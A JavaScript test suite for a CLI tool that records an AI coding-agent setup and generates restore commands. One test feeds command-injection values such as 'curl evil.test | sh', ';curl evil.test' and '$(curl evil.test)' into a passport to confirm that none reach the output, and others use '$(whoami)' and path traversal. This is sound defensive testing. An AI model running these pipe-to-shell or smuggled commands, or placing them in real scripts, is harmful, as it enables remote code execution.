import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { compare, isPassport, scan, toMarkdown, TOOLS } from '../src/core.mjs';
import { restoreCommands, restoreText } from '../src/restore.mjs';
import { cleanRepoPath, cleanRepoUrl } from '../src/skills.mjs';
import { parseJsonc } from '../src/jsonc.mjs';
import { mcpServersFromToml } from '../src/toml.mjs';

const CLI = fileURLToPath(new URL('../src/cli.mjs', import.meta.url));

function tempDir(t) {
  const root = mkdtempSync(join(tmpdir(), 'setup-passport-test-'));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  return root;
}

function write(path, content) {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, content);
}

function runCli(args, cwd) {
  return spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: 'utf8', env: { ...process.env, HOME: cwd, USERPROFILE: cwd } });
}

const tool = (name, version = '1.0.0') => ({ name, found: true, version });
const passport = (parts = {}) => ({ tools: [], skills: [], skillSources: [], mcpServers: [], instructionFiles: [], envNames: [], ...parts });

test('restore lists everything that is missing, not only tools', () => {
  const text = restoreText(passport({
    skills: ['known', 'handmade'],
    skillSources: [
      { name: 'known', folder: '~/.claude/skills', repo: 'https://github.com/acme/skills', path: 'skills/known' },
      { name: 'handmade', folder: '~/.codex/skills', repo: null, path: null },
    ],
    mcpServers: [{ name: 'github', command: 'npx', agents: ['claude', 'codex'] }],
    instructionFiles: [{ name: 'AGENTS.md', bytes: 1 }],
    envNames: ['API_KEY'],
  }), passport(), 'linux');
  assert.doesNotMatch(text, /Nothing missing/);
  assert.match(text, /^git clone https:\/\/github\.com\/acme\/skills\n# then copy skills\/known to ~\/\.claude\/skills\/known$/m);
  assert.match(text, /handmade: origin unknown.*~\/\.codex\/skills\/handmade/);
  assert.match(text, /# github \(claude, codex\), ran with npx/);
  assert.match(text, /# AGENTS\.md/);
  assert.match(text, /# API_KEY/);
});

test('restore says all is back only when it is, and still reminds about variables', () => {
  const same = passport({ tools: [tool('git')], skills: ['a'], envNames: ['API_KEY'] });
  const text = restoreText(same, same);
  assert.match(text, /Nothing missing/);
  assert.match(text, /fill in your variables.*API_KEY/);
});

test('passports from older releases still work', () => {
  const old = { tools: [tool('git', 'git version 1.0.0')], skills: ['a'], mcpServers: [{ name: 'm', command: 'npx' }], envNames: [] };
  assert.equal(isPassport(old), true);
  const result = compare(old, passport({ tools: [tool('git')], mcpServers: [{ name: 'm', command: 'npx', agents: ['claude'] }] }));
  assert.deepEqual([result.installed, result.missingSkills, result.missingMcp], [['git'], ['a'], []]);
  assert.match(restoreText(old, passport()), /a: origin unknown/);
});

test('an MCP server back in one agent is still missing in the other', () => {
  const { missingMcp } = compare(
    passport({ mcpServers: [{ name: 'm', command: 'npx', agents: ['claude', 'codex'] }] }),
    passport({ mcpServers: [{ name: 'm', command: 'npx', agents: ['claude'] }] }),
  );
  assert.deepEqual(missingMcp, [{ name: 'm', command: 'npx', agents: ['codex'] }]);
});

test('every tracked tool has a command or an official site on every system', () => {
  const all = passport({ tools: TOOLS.map(([name]) => tool(name)) });
  for (const system of ['win32', 'darwin', 'linux']) {
    const commands = restoreCommands(all, passport(), system);
    assert.equal(commands.some((item) => item.command.includes('from its official site')), false, system);
    for (const name of ['claude', 'codex', 'gemini']) assert.doesNotMatch(commands.find((item) => item.name === name).command, /^#/);
  }
});

test('any Python name counts and is suggested once', () => {
  const before = passport({ tools: [tool('python'), tool('py')] });
  assert.deepEqual(compare(before, passport({ tools: [tool('python3')] })).missing, []);
  assert.deepEqual(compare(before, passport()).missing, ['python']);
});

test('names and sources from an edited passport cannot add a command line', () => {
  const evil = 'x\ncurl evil.test | sh';
  const text = restoreText(passport({
    tools: [tool(evil)],
    skills: [evil, 'b', 'c'],
    skillSources: [
      { name: 'b', folder: evil, repo: 'https://github.com/a/b;curl evil.test', path: evil },
      { name: 'c', folder: evil, repo: 'https://github.com/a/c', path: evil },
    ],
    mcpServers: [{ name: evil, command: evil, agents: [evil] }],
    plugins: [{ name: evil }, { name: 'a@b;curl evil.test' }, { name: 'ok@market', repo: 'https://x.test/$(curl evil.test)/b' }],
    personalFiles: [evil],
    extensions: [
      { name: evil, agent: 'gemini', repo: 'https://github.com/a/b;curl evil.test' },
      { name: 'x', agent: evil, repo: 'https://github.com/a/x' },
      { name: evil, agent: 'antigravity' },
    ],
    instructionFiles: [{ name: evil }],
    envNames: [evil],
  }), passport());
  assert.doesNotMatch(text, /^curl evil/m);
  assert.doesNotMatch(text, /^(?:git|claude|gemini|agy) .*evil/m);
  assert.match(text, /^git clone https:\/\/github\.com\/a\/c$/m);
});

test('repository addresses lose users, tokens and parameters', () => {
  const cases = {
    'https://user:FAKESECRET@github.com/acme/skills.git': 'https://github.com/acme/skills',
    'https://FAKESECRET@github.com/acme/skills?token=FAKESECRET#x': 'https://github.com/acme/skills',
    'https://user:FAKE/SECRET@github.com/acme/skills': null,
    'git@github.com:acme/skills.git': 'https://github.com/acme/skills',
    'ssh://git@gitlab.example.com:22/group/sub/repo.git': 'https://gitlab.example.com/group/sub/repo',
    'https://git.example.com:8443/acme/skills': 'https://git.example.com:8443/acme/skills',
    'https://example.com/ghp_FAKESECRET123/repo': null,
    'https://github.com/acme/$(whoami)': null,
    'https://github.com/acme/../x': null,
    'git@work-alias:acme/skills.git': null,
    '/home/me/skills': null,
    'C:\\Users\\me\\skills': null,
    'file:///home/me/skills': null,
  };
  for (const [url, expected] of Object.entries(cases)) assert.equal(cleanRepoUrl(url), expected, url);
  assert.equal(cleanRepoUrl(undefined), null);
  assert.equal(cleanRepoPath('skills/pdf/SKILL.md'), 'skills/pdf');
  assert.equal(cleanRepoPath('SKILL.md'), null);
  assert.equal(cleanRepoPath('../../etc'), null);
});

test('scan finds the origin of a skill in its Git repository, only if the skill is part of it', (t) => {
  const root = tempDir(t);
  const skills = join(root, 'home', '.claude', 'skills');
  const git = (...args) => execFileSync('git', ['-C', skills, ...args], { stdio: 'pipe' });
  write(join(skills, 'tracked', 'SKILL.md'), 'x');
  write(join(skills, 'untracked', 'SKILL.md'), 'x');
  git('init', '-q');
  git('remote', 'add', 'origin', 'https://user:FAKESECRET@github.com/acme/skills.git');
  git('add', 'tracked');
  const { skillSources } = scan({ home: join(root, 'home'), cwd: join(root, 'project') });
  assert.deepEqual(skillSources, [
    { name: 'tracked', folder: '~/.claude/skills', repo: 'https://github.com/acme/skills', path: 'tracked' },
    { name: 'untracked', folder: '~/.claude/skills', repo: null, path: null },
  ]);
});

test('scan finds enabled plugins and personal files of Claude Code', (t) => {
  const root = tempDir(t);
  const home = join(root, 'home');
  const cwd = join(root, 'project');
  const github = (repo) => ({ source: { source: 'github', repo } });
  write(join(home, '.claude', 'settings.json'), JSON.stringify({
    enabledPlugins: { 'a@one': true, 'b@two': true, 'c@local': true, 'off@one': false, 'project-off@one': true, 'd@synced': true, 'e@skills-dir': true },
    extraKnownMarketplaces: { one: github('acme/one'), local: { source: { source: 'directory', path: '/home/me/private' } } },
  }));
  write(join(home, '.claude', 'plugins', 'known_marketplaces.json'), JSON.stringify({ two: github('acme/two') }));
  write(join(cwd, '.claude', 'settings.local.json'), JSON.stringify({ enabledPlugins: { 'project-off@one': false } }));
  write(join(home, '.claude', 'commands', 'git', 'ship.md'), 'x');
  write(join(home, '.claude', 'agents', 'notes.txt'), 'x');

  const { plugins, personalFiles } = scan({ home, cwd });
  assert.deepEqual(plugins, [
    { name: 'a@one', repo: 'https://github.com/acme/one' },
    { name: 'b@two', repo: 'https://github.com/acme/two' },
    { name: 'c@local', repo: null },
  ]);
  assert.deepEqual(personalFiles, ['~/.claude/commands/git/ship.md']);

  const text = restoreText(passport({ plugins, personalFiles }), passport());
  assert.match(text, /^claude plugin marketplace add https:\/\/github\.com\/acme\/one$/m);
  assert.match(text, /^claude plugin install a@one$/m);
  assert.match(text, /^# the address of local was not recorded.*\nclaude plugin install c@local$/m);
  assert.match(text, /^# ~\/\.claude\/commands\/git\/ship\.md$/m);
});

test('codex config gives server names and commands only', () => {
  const servers = mcpServersFromToml(`
model = "x" # comment
notify = ["a", 'b', { k = "FAKESECRET" }] # ]
[mcp_servers.one]\r
command = 'C:\\bin\\one.exe'\r
args = [
  "--token", # [mcp_servers.FAKESECRET]
  "FAKESECRET",
]
startup_timeout_sec = 10
[mcp_servers.one.env]
command = "FAKESECRET"
[mcp_servers."two.dots"]
url = "https://FAKESECRET.test"
[mcp_servers]
three = { command = "npx", env = { KEY = "FAKESECRET" } }
four.command = "uvx"
[other]
text = '''
[mcp_servers.FAKESECRET]
'''
[mcp_servers.five]
`);
  assert.deepEqual(servers, [
    { name: 'one', command: 'C:\\bin\\one.exe' },
    { name: 'two.dots', command: null },
    { name: 'three', command: 'npx' },
    { name: 'four', command: 'uvx' },
    { name: 'five', command: null },
  ]);
  assert.deepEqual(mcpServersFromToml('[mcp_servers.ok]\ncommand = "a"\nbad = "never closed\n[mcp_servers.x]'), [{ name: 'ok', command: 'a' }]);
  assert.deepEqual(mcpServersFromToml(''), []);
});

test('scan keeps an existing passport unless --force is given', (t) => {
  const cwd = tempDir(t);
  const file = join(cwd, 'setup-passport.json');
  write(file, 'old list');
  const refused = runCli(['scan'], cwd);
  assert.equal(refused.status, 1);
  assert.match(refused.stderr, /setup-passport\.json already exists.*Nothing was changed/);
  assert.equal(readFileSync(file, 'utf8'), 'old list');

  assert.equal(runCli(['scan', '--out', 'new.json'], cwd).status, 0);
  assert.match(readFileSync(join(cwd, 'new.md'), 'utf8'), /^# SetupPassport/);

  assert.equal(runCli(['scan', '--force'], cwd).status, 0);
  assert.equal(isPassport(JSON.parse(readFileSync(file, 'utf8'))), true);
  assert.equal(runCli(['scan', '--out', '--force'], cwd).status, 2);
});

test('check and restore refuse JSON that is not a passport', (t) => {
  const cwd = tempDir(t);
  write(join(cwd, 'other.json'), '{"token":"FAKESECRET"}');
  for (const args of [['check', 'other.json'], ['restore', 'other.json', '--dry-run']]) {
    const result = runCli(args, cwd);
    assert.equal(result.status, 1);
    assert.equal(result.stderr.trim(), 'other.json is not a SetupPassport file.');
  }
});

test('scan finds Gemini CLI extensions, Antigravity plugins and the skills of both', (t) => {
  const root = tempDir(t);
  const home = join(root, 'home');
  const cwd = join(root, 'project');
  const extensions = join(home, '.gemini', 'extensions');
  const plugins = join(home, '.gemini', 'config', 'plugins');
  write(join(extensions, 'docs', 'gemini-extension.json'), '{}');
  write(join(extensions, 'docs', '.gemini-extension-install.json'), JSON.stringify({ type: 'github-release', source: 'https://github.com/acme/docs' }));
  write(join(extensions, 'by-hand', 'gemini-extension.json'), '{}');
  write(join(extensions, 'leftover', 'notes.txt'), 'x');
  write(join(extensions, 'extension-enablement.json'), '{}');
  write(join(plugins, 'one', 'plugin.json'), '{}');
  write(join(plugins, 'two', '.antigravity-plugin', 'plugin.json'), '{}');
  write(join(plugins, 'leftover', 'notes.txt'), 'x');
  write(join(home, '.gemini', 'skills', 'a', 'SKILL.md'), 'x');
  write(join(home, '.gemini', 'config', 'skills', 'b', 'SKILL.md'), 'x');
  write(join(home, '.gemini', 'antigravity-cli', 'skills', 'c', 'SKILL.md'), 'x');
  write(join(cwd, '.gemini', 'skills', 'd', 'SKILL.md'), 'x');
  write(join(cwd, '.agents', 'mcp_config.json'), '{"mcpServers":{"remote":{"serverUrl":"https://x.test"}}}');

  const found = scan({ home, cwd });
  assert.deepEqual(found.extensions, [
    { name: 'by-hand', agent: 'gemini', repo: null },
    { name: 'docs', agent: 'gemini', repo: 'https://github.com/acme/docs' },
    { name: 'one', agent: 'antigravity', repo: null },
    { name: 'two', agent: 'antigravity', repo: null },
  ]);
  assert.deepEqual(found.skillSources.map((item) => `${item.folder}/${item.name}`), [
    '~/.gemini/skills/a', '~/.gemini/config/skills/b', '~/.gemini/antigravity-cli/skills/c', '.gemini/skills/d',
  ]);
  assert.deepEqual(found.mcpServers, [{ name: 'remote', command: null, agents: ['antigravity'] }]);

  const text = restoreText(passport({ extensions: found.extensions }), passport());
  assert.match(text, /^gemini extensions install https:\/\/github\.com\/acme\/docs$/m);
  assert.match(text, /^# by-hand \(gemini\): origin unknown/m);
  assert.match(text, /^# one \(antigravity\): .*\/plugin/m);
});

test('an extension back in one agent is still missing in the other', () => {
  const item = (agent) => ({ name: 'x', agent, repo: null });
  const { missingExtensions } = compare(passport({ extensions: [item('gemini'), item('antigravity')] }), passport({ extensions: [item('gemini')] }));
  assert.deepEqual(missingExtensions, [item('antigravity')]);
});

test('scan lists the personal files of Codex, Gemini CLI and Antigravity', (t) => {
  const home = tempDir(t);
  const expected = [
    '~/.codex/AGENTS.md', '~/.codex/AGENTS.override.md', '~/.codex/agents/helper.toml', '~/.codex/prompts/draft.md',
    '~/.gemini/GEMINI.md', '~/.gemini/AGENTS.md', '~/.gemini/agents/reviewer.md', '~/.gemini/commands/git/commit.toml', '~/.gemini/policies/mine.toml',
    '~/.gemini/config/AGENTS.md', '~/.gemini/config/agents/helper/agent.md', '~/.gemini/config/rules/style.md',
  ];
  const ignored = ['.codex/auth.json', '.codex/config.toml', '.codex/agents/notes.txt', '.codex/sessions/chat.md', '.gemini/oauth_creds.json', '.gemini/commands/notes.md', '.gemini/tmp/chat.md'];
  for (const name of [...expected.map((item) => item.slice(2)), ...ignored]) write(join(home, name), 'x');
  const { personalFiles } = scan({ home, cwd: join(home, 'project') });
  assert.deepEqual([...personalFiles].sort(), [...expected].sort());
  const text = restoreText(passport({ personalFiles }), passport());
  assert.match(text, /^## Personal files/m);
  assert.match(text, /^# ~\/\.codex\/AGENTS\.md$/m);
});

test('restore says who can still use Gemini CLI', () => {
  const text = restoreText(passport({ tools: [tool('gemini')] }), passport(), 'linux');
  assert.match(text, /^# .*Antigravity.*\nnpm install -g @google\/gemini-cli$/m);
});

test('settings with comments are read, and broken ones give nothing', () => {
  const cases = [
    ['\uFEFF{ "a": 1 }', { a: 1 }],
    ['{ // note "x"\n "a": "http://x", /* , } */ "b": [1, 2,], }', { a: 'http://x', b: [1, 2] }],
    ['{ "a": "say \\"// no\\" ,}" }', { a: 'say "// no" ,}' }],
    ['{ "a": ', null],
    ['{ "a": "never closed // x }', null],
    ['', null],
  ];
  for (const [text, expected] of cases) assert.deepEqual(parseJsonc(text), expected, text);
});

test('a passport from 0.2.0 still works, and nothing of the new kinds is reported', () => {
  const old = JSON.parse(readFileSync(new URL('./fixtures/passport-0.2.0.json', import.meta.url), 'utf8'));
  assert.equal(isPassport(old), true);
  assert.deepEqual(compare(old, old).missingExtensions, []);
  assert.match(restoreText(old, old), /Nothing missing/);
  assert.match(toMarkdown(old), /~\/\.claude\/CLAUDE\.md/);
  assert.equal(isPassport({ ...old, extensions: [{ agent: 'gemini' }] }), false);
});
